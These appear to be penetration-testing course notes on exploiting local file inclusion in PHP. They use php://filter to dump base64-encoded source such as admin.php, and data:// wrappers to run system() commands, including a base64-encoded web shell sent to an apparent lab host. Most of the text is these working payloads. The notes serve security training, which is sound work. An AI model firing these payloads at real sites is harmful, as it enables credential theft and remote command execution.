### 📦 9.2.2 PHP Wrappers

#### 🧵 php://filter Wrapper

- Used to read **source code** of PHP files.
    
- Prevents execution, shows raw file content.
    

**Example**: Accessing `admin.php` via php://filter (encoded with base64):

```
curl http://mountaindesserts.com/meteor/index.php?page=php://filter/convert.base64-encode/resource=admin.php
```

- Decode output:
    

```
echo "<base64_string>" | base64 -d
```

- May reveal credentials or logic (e.g., DB passwords).
    

#### 🧵 data:// Wrapper

- Used to **execute code** directly via the LFI vulnerability.
    
- Injects base64 or plain text PHP code directly.
    

**Plain text example**:

```
curl "http://mountaindesserts.com/meteor/index.php?page=data://text/plain,<?php%20echo%20system('ls');?>"
```

**Base64 example**:

```
echo -n '<?php echo system($_GET["cmd"]);?>' | base64
# Result: PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbImNtZCJdKTs/Pg==

curl "http://mountaindesserts.com/meteor/index.php?page=data://text/plain;base64,PD9waHAgZWNobyBzeXN0ZW0oJF9HRVRbImNtZCJdKTs/Pg==&cmd=ls"
```

> ⚠️ `allow_url_include` must be enabled in `php.ini` for `data://` to work.